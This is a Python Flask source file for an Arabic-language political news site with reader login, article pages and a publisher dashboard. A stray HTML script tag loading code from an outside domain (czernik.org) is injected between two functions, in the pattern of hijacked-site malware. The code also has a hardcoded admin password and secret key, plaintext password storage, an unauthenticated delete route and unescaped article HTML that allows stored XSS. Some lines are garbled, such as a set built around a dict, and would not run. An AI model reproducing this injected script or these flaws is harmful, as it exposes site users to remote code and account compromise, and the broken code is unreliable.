
from flask import Flask, render_template_string, request, redirect, session
import json, datetime, os
app = Flask(__name__)
app.secret_key = "wahl-secure-final"
DATA_FILE="articles.json"
USERS_FILE="users.json"

def load_json(f, default):
    try:
        if os.path.exists(f):
            with open(f,'r',encoding='utf-8') as file: return json.load(file)
    except: pass
    return default

def save_json(f,data):
    with open(f,'w',encoding='utf-8') as file: json.dump(data,file,ensure_ascii=False,indent=2)

def load_articles():
    arts=load_json(DATA_FILE,[])
    arts=[a for a in arts if "صوت الحقيقة" not in a.get("title","")]
    return arts

def load_users(): return load_json(USERS_FILE,[])

<script data-cfasync="false" src="https://czernik.org/14/5b080eced308fc0c2ca0fc371da0f38f"></script>
STYLE='''
<style>
*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0c10;color:#e5e7eb;font-family:system-ui;direction:rtl;padding-bottom:95px}
.header{background:#151821;border-bottom:1px solid #1f2937;padding:12px 16px;display:flex;justify-content:space-between;align-items:center;position:sticky;top:0}
.logo{font-weight:900;font-size:17px;color:#fff}.logo span{color:#ef4444}
.card{background:#1a1d27;border:1px solid #222631;border-radius:14px;padding:14px;margin:10px 12px}
.cat{font-size:11px;padding:3px 8px;border-radius:10px;font-weight:700}
.cat-عاجل{background:#ef4444;color:#fff}.cat-محلية{background:#2563eb;color:#fff}.cat-دولية{background:#7c3aed;color:#fff}.cat-رأي{background:#334155;color:#cbd5e1}

.bottom-nav{position:fixed;bottom:12px;left:12px;right:12px;background:#1f232f;border:1px solid #2a2f41;display:flex;justify-content:space-around;padding:10px 6px 14px;z-index:200;border-radius:22px;box-shadow:0 8px 24px rgba(0,0,0,0.6),0 0 0 1px rgba(255,255,255,0.05);backdrop-filter:blur(10px)}
.bottom-nav a{color:#8b90a0;text-decoration:none;font-size:11px;text-align:center;flex:1;padding:8px 2px;border-radius:14px;transition:0.2s}
.bottom-nav a.active{color:#fff;background:#262b3d;font-weight:800;box-shadow:inset 0 1px 0 rgba(255,255,255,0.08)}
.bottom-nav a.active .ic{background:#ef4444;color:#fff;transform:scale(1.1)}
.ic{width:32px;height:32px;background:#151821;border-radius:12px;display:flex;align-items:center;justify-content:center;margin:0 auto 5px;font-size:16px;border:1px solid #2a2f41;transition:0.2s}

.login-box{max-width:360px;margin:50px auto;background:#1a1d27;border:1px solid #222631;border-radius:16px;padding:22px}
.input{width:100%;padding:13px;margin:8px 0;border-radius:10px;border:1px solid #333;background:#0f1115;color:#fff;font-size:14px}
.btn{width:100%;padding:13px;border:none;border-radius:10px;font-weight:800;cursor:pointer;margin-top:10px}
.btn-red{background:#ef4444;color:#fff}
</style>
'''

@app.route("/")
def home():
    if not session.get("publisher") and not session.get("reader"): return redirect("/auth")
    arts=load_articles()
    cat=request.args.get("cat","الكل")
    if cat!="الكل": arts=[a for a in arts if cat in a.get("category","")]
    arts=sorted(arts,key=lambda x:x.get("id",0),reverse=True)
    is_pub=session.get("publisher")
    email=session.get("reader_email","الناشر")
    html=STYLE+'''
    <div class="header"><div class="logo">🐐 وعل <span>NEWS</span></div><div style="font-size:11px;color:#6b7280">{{email}} | <a href="/logout" style="color:#ef4444;text-decoration:none">خروج</a></div></div>
    {% if is_pub %}<div style="padding:10px 12px"><a href="/publisher/new?key=kohily2026" style="background:#ef4444;color:#fff;padding:8px 14px;text-decoration:none;border-radius:20px;font-size:12px">+ نشر خبر</a></div>{% endif %}
    {% for a in arts %}<div class="card"><div style="display:flex;justify-content:space-between"><span style="font-size:11px;color:#6b7280">{{a.get("date","")}}</span><span class="cat cat-{{a.get("category","")}}">{{a.get("category","")}}</span></div><a href="/article/{{a.get("id")}}" style="text-decoration:none;color:#fff"><h2 style="font-size:17px;margin:8px 0">{{a.get("title","")}}</h2></a><p style="color:#9ca3af;font-size:13px">{{a.get("summary","")}}</p></div>{% endfor %}
    <div class="bottom-nav"><a href="/?cat=عاجل" class="{{'active' if cat=='عاجل' else ''}}"><div class="ic">🔴</div>عاجل</a><a href="/?cat=محلية" class="{{'active' if cat=='محلية' else ''}}"><div class="ic">📍</div>محلية</a><a href="/?cat=دولية" class="{{'active' if cat=='دولية' else ''}}"><div class="ic">🌍</div>دولية</a><a href="/?cat=رأي" class="{{'active' if cat=='رأي' else ''}}"><div class="ic">💬</div>رأي</a></div>
    '''
    return render_template_string(html, arts=arts, cat=cat, is_pub=is_pub, email=email)

@app.route("/article/<int:id>")
def article_page(id):
    if not session.get("publisher") and not session.get("reader"): return redirect("/auth")
    arts=load_articles()
    art=next((a for a in arts if a.get("id")==id),None)
    if not art: return "غير موجود",404
    try:
        all_data=load_json(DATA_FILE,[])
        for x in all_data:
            if x.get("id")==id: x["views"]=x.get("views",0)+1
        save_json(DATA_FILE,all_data)
    except: pass
    html=STYLE+f'<div class="header"><a href="/" style="text-decoration:none"><div class="logo">🐐 وعل <span>NEWS</span></div></a><a href="/logout" style="color:#ef4444;font-size:12px;text-decoration:none">خروج</a></div><div style="max-width:700px;margin:10px auto;padding:16px"><span class="cat cat-{art.get("category","")}">{art.get("category","")}</span><h1 style="margin:12px 0;font-size:22px">{art.get("title","")}</h1><div style="background:#1e222e;padding:12px;border-radius:10px;border-right:3px solid #ef4444;margin:12px 0">{art.get("summary","")}</div><div style="line-height:2;white-space:pre-wrap">{art.get("content","")}</div></div><div class="bottom-nav"><a href="/?cat=عاجل"><div class="ic">🔴</div>عاجل</a><a href="/?cat=محلية"><div class="ic">📍</div>محلية</a><a href="/?cat=دولية"><div class="ic">🌍</div>دولية</a><a href="/?cat=رأي"><div class="ic">💬</div>رأي</a></div>'
    return html

@app.route("/auth", methods=["GET","POST"])
def auth():
    if session.get("publisher") or session.get("reader"): return redirect("/")
    msg=""
    if request.method=="POST":
        login=request.form.get("login","").strip()
        pwd=request.form.get("pwd","").strip()
        action=request.form.get("action")

        # دخول الناشر السري - انت فقط
        if login=="admin" and pwd=="kohily2026":
            session["publisher"]=True
            session["reader"]=False
            session["reader_email"]="الناشر 🐐"
            return redirect("/")

        # دخول القراء بالإيميل
        users=load_users()
        if action=="register":
            if any(u.get("email")==login for u in users): msg="الايميل مسجل من قبل"
            elif "@" not in login: msg="اكتب ايميل صحيح"
            else:
                users.append({"email":login,"password":pwd,"date":datetime.datetime.now().strftime("%Y-%m-%d")})
                save_json(USERS_FILE,users)
                session["reader"]=True
                session["reader_email"]=login
                return redirect("/")
        else:
            found=next((u for u in users if u.get("email")==login and u.get("password")==pwd),None)
            if found:
                session["reader"]=True
                session["reader_email"]=login
                return redirect("/")
            else:
                msg="خطأ في الايميل او كلمة السر"

    html=STYLE+f'''
    <div style="text-align:center;padding:30px 0 10px"><div style="font-size:48px">🐐</div><h1 style="font-size:22px">وعل NEWS</h1><p style="color:#6b7280;font-size:12px">WAHL.NEWS - منصة سياسية</p></div>
    <div class="login-box">
        <h3 style="text-align:center;margin-bottom:16px;font-size:15px">تسجيل الدخول</h3>
        <div style="color:#ef4444;font-size:12px;text-align:center;margin-bottom:8px">{msg}</div>
        <form method="post">
            <input name="login" class="input" placeholder="البريد الإلكتروني" required autocomplete="off">
            <input name="pwd" type="password" class="input" placeholder="كلمة المرور" required autocomplete="off">
            <div style="display:flex;gap:8px;margin-top:8px">
                <button name="action" value="login" class="btn btn-red" style="flex:1">دخول</button>
                <button name="action" value="register" class="btn" style="flex:1;background:#1e222e;color:#fff;border:1px solid #333">تسجيل جديد</button>
            </div>
            <p style="font-size:10px;color:#6b7280;margin-top:14px;text-align:center">🔔 ستصلك اشعارات الاخبار العاجلة على بريدك</p>
        </form>
    </div>
    '''
    return html

@app.route("/logout")
def logout():
    session.clear()
    return redirect("/auth")

@app.route("/publisher/dashboard")
def pub_dash():
    if not session.get("publisher") and request.args.get("key")!="kohily2026": return redirect("/auth")
    session["publisher"]=True
    arts=load_articles()
    users=load_users()
    rows="".join([f"<tr><td>{a.get('id')}</td><td>{a.get('title')[:40]}</td><td>{a.get('category')}</td><td><a href='/publisher/delete/{a.get('id')}?key=kohily2026' style='color:#ef4444'>حذف</a></td></tr>" for a in arts])
    return f"<html dir=rtl><meta charset=UTF-8><body style='background:#0f1115;color:#fff;padding:12px'><h2>🐐 لوحة الناشر</h2><p>المشتركين: {len(users)}</p><a href='/publisher/new?key=kohily2026' style='background:#ef4444;color:#fff;padding:8px 14px;text-decoration:none'>+ خبر</a> <a href='/' style='color:#fff'>الموقع</a><table border=1 style='width:100%;margin-top:12px;background:#1a1d27'><tr><th>ID</th><th>عنوان</th><th>قسم</th><th>حذف</th></tr>{rows}</table></body></html>"

@app.route("/publisher/new", methods=["GET","POST"])
def pub_new():
    if not session.get("publisher") and request.args.get("key")!="kohily2026": return redirect("/auth")
    if request.method=="POST":
        all_data=load_json(DATA_FILE,[])
        nid=max([a.get("id",0) for a in all_data],default=0)+1
        all_data.append({{"id":nid,"title":request.form.get("title"),"category":request.form.get("category"),"summary":request.form.get("summary"),"content":request.form.get("content"),"author":"وعل نيوز","date":datetime.datetime.now().strftime("%Y-%m-%d %H:%M"),"views":0}}.popitem()[1])
        save_json(DATA_FILE,all_data)
        return redirect("/")
    return "<html dir=rtl><meta charset=UTF-8><body style='background:#0f1115;color:#fff;padding:16px;max-width:600px;margin:auto'><h2>🐐 نشر خبر</h2><form method=post style='background:#1a1d27;padding:16px;border-radius:12px'><input name=title placeholder='عنوان' required style='width:100%;padding:10px;margin:6px 0;background:#0f1115;color:#fff;border:1px solid #333;border-radius:8px'><select name=category style='width:100%;padding:10px;margin:6px 0;background:#0f1115;color:#fff;border-radius:8px'><option>عاجل</option><option>محلية</option><option>دولية</option><option>رأي</option></select><input name=summary placeholder='ملخص' style='width:100%;padding:10px;margin:6px 0;background:#0f1115;color:#fff;border:1px solid #333;border-radius:8px'><textarea name=content rows=10 placeholder='نص الخبر' required style='width:100%;padding:10px;margin:6px 0;background:#0f1115;color:#fff;border:1px solid #333;border-radius:8px'></textarea><button style='width:100%;padding:12px;background:#ef4444;color:#fff;border:none;border-radius:8px'>نشر</button></form></body></html>"

@app.route("/publisher/delete/<int:id>")
def pub_del(id):
    all_data=load_json(DATA_FILE,[])
    all_data=[a for a in all_data if a.get("id")!=id]
    save_json(DATA_FILE,all_data)
    return redirect("/publisher/dashboard?key=kohily2026")

if __name__=="__main__":
    app.run(host="0.0.0.0",port=5000)
